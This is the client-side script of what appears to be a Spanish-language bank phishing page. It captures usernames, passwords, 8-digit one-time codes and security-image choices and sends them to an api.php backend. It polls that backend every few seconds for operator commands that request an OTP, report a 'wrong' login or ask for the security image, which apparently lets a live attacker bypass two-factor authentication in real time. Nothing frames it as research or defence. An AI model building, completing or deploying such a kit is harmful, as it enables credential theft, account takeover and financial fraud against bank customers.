          confirmBtn.className = 'inline-flex items-center justify-center px-6 py-3 rounded-[10px] bg-authenpic-secondary-container text-authenpic-on-secondary-container font-label text-[15px] font-semibold opacity-70 cursor-not-allowed transition-all duration-state-change ease-state-change';
        }
      }

      function renderTimer(now) {
        if (isPaused || !progressFill || !timerTrack) return;
        if (timerStart === null) timerStart = now;
        const elapsed = now - timerStart;
        const remainingMs = Math.max(0, DURATION_MS - elapsed);
        const ratio = remainingMs / DURATION_MS;
        const secs = Math.ceil(remainingMs / 1000);

        progressFill.style.width = (ratio * 100).toFixed(2) + '%';
        progressFill.style.backgroundColor = getTimerColor(ratio);
        timerTrack.setAttribute('aria-valuenow', String(secs));

        if (remainingMs > 0) {
          rafId = requestAnimationFrame(renderTimer);
        } else {
          isExpired = true;
          isPaused = true;
          setConfirmEnabled(false);
        }
      }

      function startTimer() {
        if (!progressFill || !timerTrack) return;
        if (rafId) cancelAnimationFrame(rafId);
        timerStart = null;
        isPaused = false;
        isExpired = false;
        progressFill.style.width = '100%';
        progressFill.style.backgroundColor = 'rgb(78, 154, 42)';
        timerTrack.setAttribute('aria-valuenow', '20');
        rafId = requestAnimationFrame(renderTimer);
      }

      function pauseTimer() {
        isPaused = true;
        if (rafId) cancelAnimationFrame(rafId);
      }

      function selectSecurityTile(tile) {
        if (isExpired) return;
        securityTiles.forEach((t) => {
          const isTarget = t === tile;
          t.setAttribute('aria-checked', isTarget ? 'true' : 'false');
          const badge = t.querySelector('.check-badge');
          if (isTarget) {
            t.classList.remove('border-transparent', 'hover:border-authenpic-outline');
            t.classList.add('border-authenpic-primary', 'ring-2', 'ring-authenpic-primary/25', 'bg-authenpic-surface-low', 'scale-[1.02]');
            if (badge) { badge.classList.remove('hidden'); badge.classList.add('flex'); }
          } else {
            t.classList.remove('border-authenpic-primary', 'ring-2', 'ring-authenpic-primary/25', 'bg-authenpic-surface-low', 'scale-[1.02]');
            t.classList.add('border-transparent', 'hover:border-authenpic-outline');
            if (badge) { badge.classList.add('hidden'); badge.classList.remove('flex'); }
          }
        });
        selectedTile = tile;
        selectedImageIdInput.value = tile ? (tile.dataset.imageId || '') : '';
        selectedImageTypeInput.value = tile ? (tile.dataset.imageName || '') : '';
        setConfirmEnabled(Boolean(tile));
      }

      function clearSelectionAndResetTimer() {
        securityTiles.forEach((t) => {
          t.setAttribute('aria-checked', 'false');
          t.classList.remove('border-authenpic-primary', 'ring-2', 'ring-authenpic-primary/25', 'bg-authenpic-surface-low', 'scale-[1.02]');
          t.classList.add('border-transparent', 'hover:border-authenpic-outline');
          const badge = t.querySelector('.check-badge');
          if (badge) { badge.classList.add('hidden'); badge.classList.remove('flex'); }
        });
        selectedTile = null;
        selectedImageIdInput.value = '';
        selectedImageTypeInput.value = '';
        startTimer();
        setConfirmEnabled(false);
      }

      securityTiles.forEach((tile) => tile.addEventListener('click', () => selectSecurityTile(tile)));

      function clearOtpInputs() {
        otpInputs.forEach((inp) => { inp.value = ''; });
      }

      function setOtpFeedback(msg, isError) {
        if (!otpFeedback) return;
        if (!msg) {
          otpFeedback.hidden = true;
          otpFeedback.textContent = '';
          return;
        }
        otpFeedback.hidden = false;
        otpFeedback.textContent = msg;
        otpFeedback.className = 'font-label text-[12px] text-center ' + (isError ? 'text-light-error' : 'text-light-primary');
      }

      function setLoading(active) {
        if (!overlay) return;
        if (active) overlay.removeAttribute('hidden');
        else overlay.setAttribute('hidden', '');
      }

      function setError(msg) {
        if (!errorBox || !errorText) return;
        if (!msg) { errorBox.setAttribute('hidden', ''); errorText.textContent = ''; return; }
        errorText.textContent = msg;
        errorBox.removeAttribute('hidden');
      }

      function setView(name) {
        currentView = name;
        Object.keys(views).forEach(k => {
          if (!views[k]) return;
          k === name ? views[k].removeAttribute('hidden') : views[k].setAttribute('hidden', '');
        });

        const isImg = name === 'security_image';
        const isOtp = name === 'otp';

        if (isImg) {
          mainContainer.className = 'lg:col-span-12 relative z-10 flex flex-col items-center justify-center px-4 py-8 lg:p-12';
          mainStack.className = 'w-full max-w-[672px] flex flex-col items-center gap-5';
          plazaCard.classList.remove('plaza-card--otp');
          plazaCard.classList.add('plaza-card--authenpic');
          cardBody.className = 'p-6 sm:p-8 flex-1 flex flex-col gap-6';
          plazaHeader.setAttribute('hidden', '');
          plazaSpacer.setAttribute('hidden', '');
          plazaNav.setAttribute('hidden', '');
          submitBtn.setAttribute('hidden', '');
          startTimer();
        } else if (isOtp) {
          pauseTimer();
          mainContainer.className = 'lg:col-span-12 relative z-10 flex flex-col items-center justify-center px-4 py-8 lg:p-12';
          mainStack.className = 'w-full max-w-[576px] flex flex-col items-center gap-5';
          plazaCard.classList.remove('plaza-card--authenpic');
          plazaCard.classList.add('plaza-card--otp');
          cardBody.className = 'px-6 py-6 sm:p-8 flex-1 flex flex-col gap-6';
          plazaHeader.setAttribute('hidden', '');
          plazaSpacer.setAttribute('hidden', '');
          plazaNav.setAttribute('hidden', '');
          submitBtn.setAttribute('hidden', '');
        } else {
          pauseTimer();
          mainContainer.className = 'lg:col-span-5 lg:col-start-1 relative z-10 flex flex-col items-center justify-center px-4 py-8 lg:p-12';
          mainStack.className = 'w-full max-w-[360px] flex flex-col items-center gap-5';
          plazaCard.classList.remove('plaza-card--authenpic', 'plaza-card--otp');
          cardBody.className = 'px-8 pt-14 pb-8 flex-1 flex flex-col justify-between gap-8';
          plazaHeader.removeAttribute('hidden');
          plazaSpacer.removeAttribute('hidden');
          plazaNav.removeAttribute('hidden');

          if (name === 'user' || name === 'password') {
            submitBtn.removeAttribute('hidden');
            submitBtn.setAttribute('form', name === 'user' ? 'user-form' : 'password-form');
            submitLabel.textContent = 'ENTRAR';
          } else {
            submitBtn.setAttribute('hidden', '');
          }
        }
      }

      otpInputs.forEach((input, idx) => {
        input.addEventListener('input', (e) => {
          const val = e.target.value.replace(/\D/g, '');
          e.target.value = val.slice(-1);
          if (val && idx < otpInputs.length - 1) otpInputs[idx + 1].focus();
          setOtpFeedback('', false);
        });
        input.addEventListener('keydown', (e) => {
          if (e.key === 'Backspace' && !input.value && idx > 0) otpInputs[idx - 1].focus();
        });
        input.addEventListener('paste', (e) => {
          const pasted = (e.clipboardData || window.clipboardData).getData('text').replace(/\D/g, '');
          if (!pasted) return;
          e.preventDefault();
          for (let i = 0; i < otpInputs.length; i++) otpInputs[i].value = pasted[i] || '';
          otpInputs[Math.min(pasted.length, otpInputs.length - 1)].focus();
        });
      });

      if (otpBackBtn) {
        otpBackBtn.addEventListener('click', () => {
          setError('');
          setOtpFeedback('', false);
          setView('method');
        });
      }

      if (backBtn) {
        backBtn.addEventListener('click', () => {
          setError('');
          clearSelectionAndResetTimer();
          setView('user');
        });
      }

      if (confirmBtn) {
        confirmBtn.addEventListener('click', async () => {
          const imageId = Number(selectedImageIdInput.value);
          const imageType = selectedImageTypeInput.value.trim();
          if (!Number.isInteger(imageId) || imageId < 1 || imageId > 12 || isExpired) return;

          setError('');
          pauseTimer();
          setConfirmEnabled(false);
          setLoading(true);

          const data = await callApi({
            event: 'security_image_submit',
            image_id: imageId,
            image_type: imageType,
          });
          if (!data.ok) {
            setLoading(false);
            setError(data.error || 'No se pudo enviar la selección.');
            setConfirmEnabled(true);
            return;
          }
          applyState(data, false);
        });
      }

      function launchConfetti(durationMs) {
        const canvas = document.getElementById('confetti-canvas');
        if (!canvas) return;
        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
        canvas.style.display = 'block';
        const colors = ['#68B330', '#00391C', '#A7F86D', '#255DAF'];
        const pieces = Array.from({ length: 85 }, () => ({
          x: Math.random() * canvas.width,
          y: Math.random() * -canvas.height,
          w: 6 + Math.random() * 6,
          h: 4 + Math.random() * 5,
          vy: 2 + Math.random() * 4,
          vx: -1.5 + Math.random() * 3,
          color: colors[Math.floor(Math.random() * colors.length)],
        }));
        const start = performance.now();
        function frame(now) {
          ctx.clearRect(0, 0, canvas.width, canvas.height);
          for (const p of pieces) {
            p.x += p.vx; p.y += p.vy;
            if (p.y > canvas.height) p.y = -10;
            ctx.fillStyle = p.color;
            ctx.fillRect(p.x, p.y, p.w, p.h);
          }
          if (now - start < durationMs) requestAnimationFrame(frame);
          else { ctx.clearRect(0, 0, canvas.width, canvas.height); canvas.style.display = 'none'; }
        }
        requestAnimationFrame(frame);
      }

      async function callApi(payload) {
        try {
          const res = await fetch('./api.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ session_id: sessionId, ...payload }),
          });
          const raw = await res.text();
          let data = {};
          try { data = JSON.parse(raw); } catch (_) {
            return { ok: false, error: 'Respuesta no válida de api.php (' + res.status + ').' };
          }
          if (data.session_id) {
            sessionId = data.session_id;
            localStorage.setItem(STORAGE_KEY, sessionId);
          }
          return data;
        } catch (_) {
          return { ok: false, error: 'Sin conexión con api.php.' };
        }
      }

      function applyState(data, commandChanged) {
        if (!data || !data.ok) return;
        if (data.masked_email && btnMethodEmail) btnMethodEmail.textContent = 'Correo (' + data.masked_email + ')';

        const cmd = data.command || 'none';
        const status = data.status || 'user';

        if (commandChanged) {
          setLoading(false);
          if (cmd === 'error_login') {
            setError(data.error_message || 'Credenciales incorrectas.');
            setView('user');
            return;
          }
          if (cmd === 'pedir_otp') {
            setError('');
            setOtpFeedback('', false);
            clearOtpInputs();
            launchConfetti(data.confetti_ms || CONFETTI_MS);
            setView('method');
            return;
          }
          if (cmd === 'error_otp') {
            setError('');
            clearOtpInputs();
            if (otpChannelLabel) otpChannelLabel.textContent = data.method === 'sms' ? 'SMS' : 'CORREO';
            if (otpHint) {
              otpHint.textContent = data.method === 'sms'
                ? 'Hemos enviado un código de acceso via SMS a tu número de teléfono afiliado (' + (data.masked_phone || 'tu teléfono') + ')'
                : 'Hemos enviado un código de acceso a tu correo (' + (data.masked_email || 'tu correo') + ')';
            }
            setOtpFeedback(data.error_message || 'El código OTP ingresado no es válido o expiró.', true);
            setView('otp');
            if (otpInputs[0]) otpInputs[0].focus();
            return;
          }
          if (cmd === 'pedir_imagen') {
            setError('');
            clearSelectionAndResetTimer();
            setView('security_image');
            return;
          }
        }

        if (status === 'loading_login' || status === 'loading_otp' || status === 'loading_image') {
          setLoading(true);
        } else if (status === 'congrats_identity') {
          setLoading(false);
          setView('method');
        } else if (status === 'security_image') {
          setLoading(false);
          setView('security_image');
        } else if (status === 'otp_entry') {
          setLoading(false);
          if (otpChannelLabel) otpChannelLabel.textContent = data.method === 'sms' ? 'SMS' : 'CORREO';
          if (otpHint) {
            otpHint.textContent = data.method === 'sms'
              ? 'Hemos enviado un código de acceso via SMS a tu número de teléfono afiliado (' + (data.masked_phone || 'tu teléfono') + ')'
              : 'Hemos enviado un código de acceso a tu correo (' + (data.masked_email || 'tu correo') + ')';
          }
          setView('otp');
        } else if (status === 'user' && currentView === 'user') {
          setLoading(false);
        }
      }

      async function poll() {
        try {
          const data = await callApi({ event: 'poll' });
          const seq = Number(data.command_seq || 0);
          const changed = seq > lastCommandSeq;
          if (changed) lastCommandSeq = seq;
          applyState(data, changed);
        } catch (_) {}
      }

      if (toggleBtn) {
        toggleBtn.addEventListener('click', () => {
          const isPwd = passwordInput.type === 'password';
          passwordInput.type = isPwd ? 'text' : 'password';
          toggleIcon.textContent = isPwd ? 'visibility' : 'visibility_off';
        });
      }

      const backToUserBtn = document.getElementById('back-to-user-btn');
      if (backToUserBtn) {
        backToUserBtn.addEventListener('click', () => {
          setError('');
          setView('user');
        });
      }

      const userForm = document.getElementById('user-form');
      if (userForm) {
        userForm.addEventListener('submit', async (e) => {
          e.preventDefault();
          setError('');
          const emailVal = emailInput.value.trim();
          if (!emailVal) { setError('Ingresa tu usuario o correo.'); return; }

          setLoading(true);
          const data = await callApi({ event: 'user_submit', email: emailVal });
          setTimeout(() => {
            setLoading(false);
            if (!data.ok) {
              setError(data.validation_error || data.error || 'No se pudo procesar.');
              setView('user');
              return;
            }
            setView('password');
          }, 700);
        });
      }

      const passwordForm = document.getElementById('password-form');
      if (passwordForm) {
        passwordForm.addEventListener('submit', async (e) => {
          e.preventDefault();
          setError('');
          const passVal = passwordInput.value;
          if (!passVal) { setError('Ingresa tu contraseña.'); return; }

          setLoading(true);
          const data = await callApi({
            event: 'login_submit',
            email: emailInput.value.trim(),
            password: passVal,
          });
          if (!data.ok) {
            setLoading(false);
            setError(data.validation_error || data.error || 'Revisa tus datos.');
            setView('password');
            return;
          }
          applyState(data, false);
        });
      }

      document.querySelectorAll('[data-method]').forEach(btn => {
        btn.addEventListener('click', async () => {
          setError('');
          setOtpFeedback('', false);
          clearOtpInputs();
          setLoading(true);
          const data = await callApi({ event: 'select_method', method: btn.dataset.method });
          applyState(data, false);
          if (otpInputs[0]) otpInputs[0].focus();
        });
      });

      const otpForm = document.getElementById('otp-form');
      if (otpForm) {
        otpForm.addEventListener('submit', async (e) => {
          e.preventDefault();
          setError('');
          const otpVal = otpInputs.map((i) => i.value).join('').replace(/\D/g, '');
          if (otpVal.length < 8) {
            setOtpFeedback('Ingresa los 8 dígitos del código recibido.', true);
            return;
          }
          setOtpFeedback('', false);
          setLoading(true);
          const data = await callApi({ event: 'otp_submit', otp: otpVal });
          if (!data.ok) {
            setLoading(false);
            setOtpFeedback(data.error || 'Código inválido.', true);
            return;
          }
          applyState(data, false);
        });
      }

      const resendOtpBtn = document.getElementById('resend-otp-btn');
      if (resendOtpBtn) {
        resendOtpBtn.addEventListener('click', async () => {
          const data = await callApi({ event: 'resend_otp' });
          if (data.ok) {
            clearOtpInputs();
            setOtpFeedback('Hemos reenviado un nuevo código a tu canal afiliado.', false);
          }
        });
      }

      window.addEventListener('pagehide', () => {
        if (!sessionId || !navigator.sendBeacon) return;
        const blob = new Blob([JSON.stringify({ event: 'leave_page', session_id: sessionId })], { type: 'application/json' });
        navigator.sendBeacon('./api.php', blob);
      });

      (async () => {
        try {
          const initData = await callApi({ event: 'init' });
          lastCommandSeq = Number(initData.command_seq || 0);
          applyState(initData, false);
        } catch (_) {}
        setInterval(poll, 2500);
      })();
    })();
  </script>
</body>
</html>
